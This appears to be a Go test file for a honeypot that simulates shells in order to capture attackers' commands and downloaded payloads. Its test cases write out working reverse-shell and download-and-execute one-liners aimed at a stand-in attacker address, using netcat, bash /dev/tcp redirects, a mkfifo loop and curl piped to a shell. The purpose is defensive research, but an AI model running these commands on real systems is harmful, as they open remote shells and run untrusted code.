package holodeck

import (
	"bufio"
	"context"
	"io"
	"net"
	"slices"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/env/ubuntuamd64"
	"github.com/tstromberg/confuSSHion/pkg/env/windows11"
	"github.com/tstromberg/confuSSHion/pkg/store"
)

func TestParseNC(t *testing.T) {
	for _, tt := range []struct {
		args       string
		ok         bool
		host, exec string
	}{
		{"185.221.64.112 4545", true, "185.221.64.112", ""},
		{"-nv 185.221.64.112 4545", true, "185.221.64.112", ""},
		{"-w 5 c2.example 80", true, "c2.example", ""},
		{"-e /bin/sh 185.221.64.112 4545", true, "185.221.64.112", "/bin/sh"},
		{"185.221.64.112 4545 -e /bin/bash", true, "185.221.64.112", "/bin/bash"},
		{"-e/bin/sh 185.221.64.112 4545", true, "185.221.64.112", "/bin/sh"},
		{"-c 'sh -i' 185.221.64.112 4545", false, "", ""}, // quoting is the shell's; this has three operands
		{"--sh-exec sh 185.221.64.112 4545", true, "185.221.64.112", "sh"},
		{"-lvnp 4444", false, "", ""},
		{"-zv 10.0.0.1 22", false, "", ""},
		{"-u 185.221.64.112 53", false, "", ""},
		{"-e /usr/bin/python3 185.221.64.112 4545", false, "", ""},
		{"185.221.64.112 http", false, "", ""},
		{"185.221.64.112", false, "", ""},
	} {
		c, ok := parseNC(strings.Fields(tt.args))
		if ok != tt.ok || (ok && (c.host != tt.host || c.exec != tt.exec)) {
			t.Errorf("parseNC(%q) = %+v %v, want ok=%v host=%q exec=%q", tt.args, c, ok, tt.ok, tt.host, tt.exec)
		}
	}
}

// fakeServer is a Dialer whose connections reach serve over loopback, as
// if at 185.221.64.112:4545.
type fakeServer struct {
	serve  func(conn net.Conn)
	dialed []string
}

func (f *fakeServer) DialTCP(ctx context.Context, address string) (net.Conn, error) {
	f.dialed = append(f.dialed, address)
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		return nil, err
	}
	go func() {
		defer ln.Close() //nolint:errcheck // test listener
		server, err := ln.Accept()
		if err != nil {
			return
		}
		defer server.Close() //nolint:errcheck // test connection
		f.serve(server)
	}()
	var d net.Dialer
	client, err := d.DialContext(ctx, "tcp", ln.Addr().String())
	if err != nil {
		return nil, err
	}
	return remoteConn{client}, nil
}

func (f *fakeServer) Limit() int64 { return 1 << 20 }

// remoteConn reports the intruder's address, as a TCP connection would.
type remoteConn struct{ net.Conn }

func (remoteConn) RemoteAddr() net.Addr {
	return &net.TCPAddr{IP: net.ParseIP("185.221.64.112"), Port: 4545}
}

type sample struct{ path, url, data string }

func newNetcatDeck(t *testing.T, srv *fakeServer) (*Holodeck, *[]sample) {
	t.Helper()
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // test cleanup
	ub, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	var samples []sample
	h := New(Config{Store: st, Env: ub, Net: srv, OnSample: func(p, url string, _, data []byte) {
		samples = append(samples, sample{p, url, string(data)})
	}})
	return h, &samples
}

// TestNetcatPipeToShell replays `nc HOST PORT|sh`: the script the server
// sends runs in the simulated shell and is kept as a sample.
func TestNetcatPipeToShell(t *testing.T) {
	script := "cd /tmp\necho stage-$((40+2)) >/tmp/nc-stage\ncat /tmp/nc-stage\nuname -m\n"
	srv := &fakeServer{serve: func(c net.Conn) { _, _ = c.Write([]byte(script)) }} //nolint:errcheck // the test reads what arrived
	h, samples := newNetcatDeck(t, srv)
	res := execNC(t, h, "nc 185.221.64.112 4545|sh")
	if len(srv.dialed) != 1 || srv.dialed[0] != "185.221.64.112:4545" {
		t.Errorf("dialed %q", srv.dialed)
	}
	if !strings.Contains(res.Stdout, "stage-42\n") || !strings.Contains(res.Stdout, "x86_64\n") {
		t.Errorf("stdout = %q, stderr = %q", res.Stdout, res.Stderr)
	}
	var got *sample
	for i := range *samples {
		if (*samples)[i].url == "tcp://185.221.64.112:4545" {
			got = &(*samples)[i]
		}
	}
	if got == nil || got.path != "/dev/tcp/185.221.64.112/4545" || got.data != script {
		t.Errorf("samples = %+v, want the script from tcp://185.221.64.112:4545", *samples)
	}
}

// TestNetcatHarvestWithoutBinary checks the persona-independent fallback: an
// environment that has neither nc nor a Unix shell still yields the bytes the
// peer sends, while retaining its authentic command-not-found response.
func TestNetcatHarvestWithoutBinary(t *testing.T) {
	payload := "#!/bin/sh\necho fallback-captured\n" + strings.Repeat("#", 64)
	srv := &fakeServer{serve: func(c net.Conn) { _, _ = c.Write([]byte(payload)) }} //nolint:errcheck // test peer
	nt4, err := windows11.NewNT40(nil, windows11.Config{})
	if err != nil {
		t.Fatal(err)
	}
	var samples []sample
	h := New(Config{Env: nt4, Net: srv, OnSample: func(p, url string, _, data []byte) {
		samples = append(samples, sample{p, url, string(data)})
	}})
	res := execNC(t, h, "nc 185.221.64.112 4545|sh")
	h.WaitURLFetches()

	if res.ExitCode == 0 || !strings.Contains(res.Stderr, "not recognized") {
		t.Errorf("NT4 response exit=%d stdout=%q stderr=%q", res.ExitCode, res.Stdout, res.Stderr)
	}
	if len(srv.dialed) != 1 || len(samples) != 1 {
		t.Fatalf("dialed=%v samples=%+v", srv.dialed, samples)
	}
	if samples[0].url != "tcp://185.221.64.112:4545" || samples[0].data != payload {
		t.Errorf("sample=%+v", samples[0])
	}
}

func TestExtractInputTCPCalls(t *testing.T) {
	got := extractInputTCPCalls(`echo x; /usr/bin/nc -w 3 185.221.64.112 4545 | sh; ncat.exe 203.0.113.7 8080`)
	if len(got) != 2 || got[0].host != "185.221.64.112" || got[0].port != "4545" ||
		got[1].host != "203.0.113.7" || got[1].port != "8080" {
		t.Fatalf("calls = %+v", got)
	}
}

// TestNetcatReverseShell replays `nc -e /bin/sh HOST PORT`: each command the
// server sends runs, keeping the shell's state, and its output goes back.
func TestNetcatReverseShell(t *testing.T) {
	replies := make(chan string, 1)
	srv := &fakeServer{serve: func(c net.Conn) {
		r := bufio.NewReader(c)
		var got strings.Builder
		for _, cmd := range []string{"cd /tmp", "pwd", "id -u", "echo done with this host"} {
			if _, err := c.Write([]byte(cmd + "\n")); err != nil {
				break
			}
			if cmd == "cd /tmp" {
				continue // no output to wait for
			}
			_ = c.SetReadDeadline(time.Now().Add(5 * time.Second)) //nolint:errcheck // a failed deadline fails the read
			line, err := r.ReadString('\n')
			got.WriteString(line)
			if err != nil {
				break
			}
		}
		replies <- got.String()
	}}
	h, samples := newNetcatDeck(t, srv)
	execNC(t, h, "nc -e /bin/sh 185.221.64.112 4545")
	select {
	case got := <-replies:
		if want := "/tmp\n0\ndone with this host\n"; got != want {
			t.Errorf("server received %q, want %q", got, want)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("the server never finished: nc did not connect")
	}
	if len(*samples) == 0 || !strings.Contains((*samples)[len(*samples)-1].data, "id -u\n") {
		t.Errorf("samples = %+v", *samples)
	}
}

// TestNetcatOffline checks that without a Dialer nc fails as an unreachable
// server would, and other nc modes are left alone.
func TestNetcatOffline(t *testing.T) {
	h, _ := newNetcatDeck(t, nil)
	h.net = nil
	res := execNC(t, h, "nc -v 185.221.64.112 4545; echo rc=$?")
	if !strings.Contains(res.Stderr, "nc: connect to 185.221.64.112 port 4545 (tcp) failed: Connection timed out") ||
		!strings.Contains(res.Stdout, "rc=1") {
		t.Errorf("offline nc = %q %q", res.Stdout, res.Stderr)
	}
}

// execNC runs cmd as an HTTP exploit's command would run.
func execNC(t *testing.T, h *Holodeck, cmd string) ExecResult {
	t.Helper()
	return h.Exec(t.Context(), &ExecRequest{RemoteAddr: "198.51.100.7:40000", User: "root", AuthMethod: "http/test", Cmd: cmd})
}

// converse is a server that sends script, then returns on got everything
// the honeypot sends back until it closes the connection.
func converse(script string, got chan<- string) func(net.Conn) {
	return func(c net.Conn) {
		_, _ = c.Write([]byte(script))                          //nolint:errcheck // the test checks what came back
		_ = c.(*net.TCPConn).CloseWrite()                       //nolint:errcheck // done sending, as a batch-driven bot is
		_ = c.SetReadDeadline(time.Now().Add(10 * time.Second)) //nolint:errcheck // a failed deadline fails the read
		b, _ := io.ReadAll(c)                                   //nolint:errcheck // a timeout returns what arrived
		got <- string(b)
	}
}

// reply waits for what converse collected.
func reply(t *testing.T, got <-chan string) string {
	t.Helper()
	select {
	case s := <-got:
		return s
	case <-time.After(15 * time.Second):
		t.Fatal("the server never finished: nothing connected")
		return ""
	}
}

// TestDevTCPReverseShell replays the bash reverse shells: commands the
// server sends run as they arrive, multi-line ones included, and an
// interactive shell prompts as bash -i does without a terminal.
func TestDevTCPReverseShell(t *testing.T) {
	for _, tt := range []struct {
		cmd  string
		want []string
	}{
		{`bash -c 'bash -i >& /dev/tcp/185.221.64.112/4545 0>&1'`, []string{
			"bash: cannot set terminal process group (", "bash: no job control in this shell\n",
			"0\n", "n1\nn2\n", "exit\n",
		}},
		{`bash -c '0<&196;exec 196<>/dev/tcp/185.221.64.112/4545; sh <&196 >&196 2>&196'`, []string{"0\n", "n1\nn2\n"}},
		{`bash -c 'exec 5<>/dev/tcp/185.221.64.112/4545;cat <&5 | while read line; do $line 2>&5 >&5; done'`, []string{"0\n"}},
	} {
		got := make(chan string, 1)
		srv := &fakeServer{serve: converse("id -u\nfor i in 1 2; do\necho n$i\ndone\n", got)}
		h, samples := newNetcatDeck(t, srv)
		execNC(t, h, tt.cmd)
		out := reply(t, got)
		for _, w := range tt.want {
			if !strings.Contains(out, w) {
				t.Errorf("%s: server received %q, missing %q", tt.cmd, out, w)
			}
		}
		if len(srv.dialed) != 1 || len(*samples) == 0 || (*samples)[len(*samples)-1].url != "tcp://185.221.64.112:4545" {
			t.Errorf("%s: dialed %q, samples %+v", tt.cmd, srv.dialed, *samples)
		}
	}
}

// TestDevTCPScript replays a stager that downloads a script over
// /dev/tcp and pipes it to sh.
func TestDevTCPScript(t *testing.T) {
	script := "echo staged-$((6*7)) from a stager long enough to keep\n"
	srv := &fakeServer{serve: func(c net.Conn) { _, _ = c.Write([]byte(script)) }} //nolint:errcheck // the test reads what arrived
	h, samples := newNetcatDeck(t, srv)
	res := execNC(t, h, `bash -c 'cat </dev/tcp/185.221.64.112/4545 | sh'`)
	if !strings.Contains(res.Stdout, "staged-42 from") {
		t.Errorf("stdout = %q, stderr = %q", res.Stdout, res.Stderr)
	}
	if len(*samples) == 0 || (*samples)[len(*samples)-1].data != script {
		t.Errorf("samples = %+v", *samples)
	}
	// dash has no /dev/tcp: it opens a file that is not there.
	res = execNC(t, h, `sh -c 'cat </dev/tcp/185.221.64.112/4545'`)
	if len(srv.dialed) != 1 || !strings.Contains(res.Stderr, "cannot open /dev/tcp/185.221.64.112/4545") {
		t.Errorf("dash: dialed %q, stderr %q", srv.dialed, res.Stderr)
	}
}

// TestNetcatFIFOLoop replays the mkfifo reverse shell, whose loop through
// the named pipe makes nc a shell's input and output.
func TestNetcatFIFOLoop(t *testing.T) {
	got := make(chan string, 1)
	srv := &fakeServer{serve: converse("id -u\necho looped\n", got)}
	h, _ := newNetcatDeck(t, srv)
	execNC(t, h, "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 185.221.64.112 4545 >/tmp/f")
	if out := reply(t, got); !strings.Contains(out, "0\nlooped\n") {
		t.Errorf("server received %q", out)
	}
	// Without the named pipe, nc sends its input, and its output is only a file.
	got = make(chan string, 1)
	srv.serve = converse("id -u\n", got)
	res := execNC(t, h, "echo hi | nc 185.221.64.112 4545 >/tmp/reply; cat /tmp/reply")
	if out := reply(t, got); out != "hi\n" || res.Stdout != "id -u\n" {
		t.Errorf("plain file: server received %q, stdout %q", out, res.Stdout)
	}
}

// TestCurlPipeCaptured checks that a download written to stdout, as in
// curl URL | sh, is kept as a sample like one saved to a file.
func TestCurlPipeCaptured(t *testing.T) {
	h, samples := newNetcatDeck(t, nil)
	execNC(t, h, "curl -s http://localhost:3000/ | head -c 1")
	for _, s := range *samples {
		if s.url == "http://localhost:3000/" && strings.HasPrefix(s.path, "/dev/stdout/") && len(s.data) > 32 {
			return
		}
	}
	t.Errorf("samples = %+v, want the page curl wrote to stdout", *samples)
}

// TestSubstitutedScriptCaptured runs scripts the way droppers that want to
// keep the terminal do.
func TestSubstitutedScriptCaptured(t *testing.T) {
	for _, cmd := range []string{
		"bash <(curl -s http://localhost:3000/)",
		"source <(curl -s http://localhost:3000/)",
	} {
		h, samples := newNetcatDeck(t, nil)
		execNC(t, h, cmd)
		if !slices.ContainsFunc(*samples, func(s sample) bool { return s.url == "http://localhost:3000/" && len(s.data) > 32 }) {
			t.Errorf("%s: samples = %+v, want the page curl wrote", cmd, *samples)
		}
	}
}

type failingDialer struct {
	mu     sync.Mutex
	err    error
	dialed []string
}

func (f *failingDialer) DialTCP(_ context.Context, address string) (net.Conn, error) {
	f.mu.Lock()
	f.dialed = append(f.dialed, address)
	f.mu.Unlock()
	return nil, f.err
}

func (*failingDialer) Limit() int64 { return 1 << 20 }

// TestNetcatFailedDialNotRedialedAndRecordsXfer verifies that a failed outbound
// nc dial is NOT redialed by harvestInputTCP in the same command, emits an
// xfer telemetry event immediately after the cmd event, and can still be
// retried in a later session.
func TestNetcatFailedDialNotRedialedAndRecordsXfer(t *testing.T) {
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // test cleanup
	ub, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	dialer := &failingDialer{err: syscall.ECONNREFUSED}
	h := New(Config{Store: st, Env: ub, Net: dialer})

	res := execNC(t, h, "nc 185.221.64.112 4545|sh")
	h.WaitURLFetches()

	dialer.mu.Lock()
	firstDials := len(dialer.dialed)
	dialer.mu.Unlock()
	if firstDials != 1 {
		t.Fatalf("dial count = %d, want 1 (harvestInputTCP must not redial failed nc target)", firstDials)
	}
	events, err := st.ListEvents(t.Context(), res.SID)
	if err != nil {
		t.Fatal(err)
	}
	cmdIdx, xferIdx := -1, -1
	for i, ev := range events {
		if ev.Kind == "cmd" {
			cmdIdx = i
		}
		if ev.Kind == "xfer" {
			xferIdx = i
		}
	}
	if cmdIdx < 0 || xferIdx != cmdIdx+1 {
		t.Fatalf("events = %+v, want xfer immediately after cmd", events)
	}
	xfer := events[xferIdx]
	if xfer.Input != "" || xfer.ExitCode != 0 {
		t.Errorf("xfer event input=%q exit=%d, want empty input and exit 0", xfer.Input, xfer.ExitCode)
	}
	for _, want := range []string{"tool=nc", `target="185.221.64.112:4545"`, "rx=0 tx=0", `status="connection refused"`} {
		if !strings.Contains(xfer.Output, want) {
			t.Errorf("xfer.Output = %q, missing %q", xfer.Output, want)
		}
	}

	// A later session should still attempt the target rather than caching the failure.
	execNC(t, h, "nc 185.221.64.112 4545|sh")
	h.WaitURLFetches()
	dialer.mu.Lock()
	totalDials := len(dialer.dialed)
	dialer.mu.Unlock()
	if totalDials != 2 {
		t.Errorf("total dials across two sessions = %d, want 2", totalDials)
	}
}

func TestNetcatSuccessRecordsXferBytes(t *testing.T) {
	script := "echo hello-from-nc\n" + strings.Repeat("#", 40) + "\n"
	srv := &fakeServer{serve: func(c net.Conn) { _, _ = c.Write([]byte(script)) }} //nolint:errcheck // test server
	st, err := store.Open(t.Context(), "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = st.Close() }) //nolint:errcheck // test cleanup
	ub, err := ubuntuamd64.New(nil, ubuntuamd64.Config{})
	if err != nil {
		t.Fatal(err)
	}
	h := New(Config{Store: st, Env: ub, Net: srv})
	res := execNC(t, h, "nc 185.221.64.112 4545|sh")
	events, err := st.ListEvents(t.Context(), res.SID)
	if err != nil {
		t.Fatal(err)
	}
	var gotXfer string
	for _, ev := range events {
		if ev.Kind == "xfer" {
			gotXfer = ev.Output
		}
	}
	if !strings.Contains(gotXfer, "tool=nc") || !strings.Contains(gotXfer, `target="185.221.64.112:4545"`) ||
		!strings.Contains(gotXfer, "tx=0") || strings.Contains(gotXfer, "rx=0") {
		t.Errorf("xfer event = %q, want non-zero rx and tx=0", gotXfer)
	}
}
